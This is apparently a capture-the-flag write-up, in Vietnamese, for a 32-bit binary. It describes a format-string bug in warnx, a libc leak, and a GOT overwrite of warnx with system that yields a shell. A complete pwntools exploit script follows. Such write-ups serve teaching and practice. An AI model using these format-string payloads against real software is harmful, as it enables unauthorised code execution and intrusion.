# 1. Find Bug :
![](./images/1.png)
![](./images/2.png)
![](./images/3.png)

- `warnx` là hàm giống `print` và ta có bug `formatstring` ở đây

# 2. Idea :
![](./images/4.png)
- `checksec` ta thấy `RELRO : Partial` -> có thể overwrite `got warnx` -> `system`

# 3. Exploit :
![](./images/5.png)
- Ta thấy vị trí của địa chỉ thuộc libc nếu đếm tuần từ stack là 72 nhưng `tham số %` chỉ là 71 -> leak libc
```
sla(b'> ', b'1')
sa(b'Input: ', b'%71$p')
sla(b'> ', b'2')
p.recvuntil(b'string_patched: ')
libc_leak = int(p.recvline(), 16)
log.info(f"libc_leak : {hex(libc_leak)}")
libc.address = libc_leak - 0x18637
log.info(f"libc_base : {hex(libc.address)}")
```

- Như debug ở ảnh dưới ta thấy `system address` & `warnx got` khác nhau 3 byte cuối -> kết hợp `%c%n` để overwrite lần lượt 1byte rồi 2byte của `warnx` -> `system` 
![](./images/6.png)
-----------
```
system = libc.address + 0x3a940

sla(b'> ', b'1')
payload = f'%{system & 0xff}c%13$hhn'.encode()
payload += f'%{((system >> 8) & 0xffff) - (system & 0xff)}c%14$hn'.encode()
payload = payload.ljust(32, b'P')
payload += p32(exe.got.warnx)
payload += p32(exe.got.warnx + 1)
sa(b'Input: ', payload)
sla(b'> ', b'2')
```
- Cuối cùng là chạy hàm `print()` với tham số `/bin/sh\0` tự thêm ở `input()` -> get shell

## SCRIPT :
```
#!/usr/bin/python3

from pwn import *

exe = ELF("./string_patched")
libc = ELF("./libc.so.6")

context.binary = exe

s   = lambda data: p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*input+26
        b*print+6
        c
        ''')
        input()


if args.REMOTE:
    p = remote('')
else:
    p = process([exe.path])
GDB()
sla(b'> ', b'1')
sa(b'Input: ', b'%71$p')
sla(b'> ', b'2')
p.recvuntil(b'string_patched: ')
libc_leak = int(p.recvline(), 16)
log.info(f"libc_leak : {hex(libc_leak)}")
libc.address = libc_leak - 0x18637
log.info(f"libc_base : {hex(libc.address)}")

system = libc.address + 0x3a940

sla(b'> ', b'1')
payload = f'%{system & 0xff}c%13$hhn'.encode()
payload += f'%{((system >> 8) & 0xffff) - (system & 0xff)}c%14$hn'.encode()
payload = payload.ljust(32, b'P')
payload += p32(exe.got.warnx)
payload += p32(exe.got.warnx + 1)
sa(b'Input: ', payload)
sla(b'> ', b'2')

sla(b'> ', b'1')
sa(b'Input: ', b'/bin/sh\0')
sla(b'> ', b'2')






p.interactive()
```

# 4. Get shell :
![](./images/7.png)

# 5. Learned :
- 32bit, `tham số %` đầu tiên tính từ stack
- Khi muốn leak hay overwrite `tham số %` đều phải trừ đi 1 khi tính từ `tel`